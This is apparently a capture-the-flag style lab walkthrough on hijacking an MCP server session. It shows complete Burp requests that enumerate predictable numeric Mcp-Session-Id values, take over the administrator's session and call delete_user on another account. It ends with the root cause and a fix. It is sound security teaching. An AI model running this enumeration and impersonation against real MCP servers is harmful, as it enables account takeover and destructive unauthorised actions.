# MCP Session Hijacking: Session ID Enumeration

### Lab: Hijack the administrator's session and delete another user.

### 1. Get your API key

1. Log in to your account.
2. Open **My account**.
3. Copy your API key.

### 2. Initialize MCP

**Burp Repeater request:**

```http
POST /mcp HTTP/1.1
Host: YOUR-LAB-HOST
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer YOUR-API-KEY

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

**Notice:** The response contains an `Mcp-Session-Id` header.

Copy your session ID. It should be a small number.

### 3. Test session-based authentication

Call `get_account_details` using your session ID.

**Burp Repeater request:**

```http
POST /mcp HTTP/1.1
Host: YOUR-LAB-HOST
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: YOUR-SESSION-ID

{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"get_account_details","arguments":{}}}
```

**Notice:**
- The request succeeds without an `Authorization` header.
- The server identifies you using only the session ID.

### 4. Enumerate session IDs using Burp Intruder

Send the Step 3 request to **Burp Intruder**.

**Request with payload position:**

```http
POST /mcp HTTP/1.1
Host: YOUR-LAB-HOST
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: §YOUR-SESSION-ID§

{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"get_account_details","arguments":{}}}
```

**Intruder configuration:**

1. Select the `Mcp-Session-Id` value as the payload position.
2. Go to **Payloads**.
3. Select payload type **Numbers**.
4. Configure:
    - From: Your session ID
    - To: `1`
    - Step: `-1`
5. Start the attack.

### 5. Find the administrator session

Inspect the Intruder responses.

Find the response containing:

```text
administrator
```

Note the session ID that returned the administrator's account details.

### 6. List administrator tools

Replace your session ID with the administrator's session ID.

**Burp Repeater request:**

```http
POST /mcp HTTP/1.1
Host: YOUR-LAB-HOST
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: ADMIN-SESSION-ID

{"jsonrpc":"2.0","id":3,"method":"tools/list"}
```

**Notice:** The administrator's tool list includes `delete_user`.

### 7. Delete Carlos

**Burp Repeater request:**

```http
POST /mcp HTTP/1.1
Host: YOUR-LAB-HOST
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: ADMIN-SESSION-ID

{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

### 8. Solve the lab

The server deletes `carlos`.

**Vulnerability:** Insecure Session Management / Session ID Enumeration.

**Root cause:** Session IDs are predictable, allowing an attacker to enumerate another user's session and impersonate that user.

**Key lesson:** Session IDs must be unpredictable, sufficiently random, and securely validated.

---

**Replace these values:**
- `YOUR-LAB-HOST` = Your actual lab hostname.
- `YOUR-API-KEY` = Your API key.
- `YOUR-SESSION-ID` = Your session ID.
- `ADMIN-SESSION-ID` = The administrator's discovered session ID.
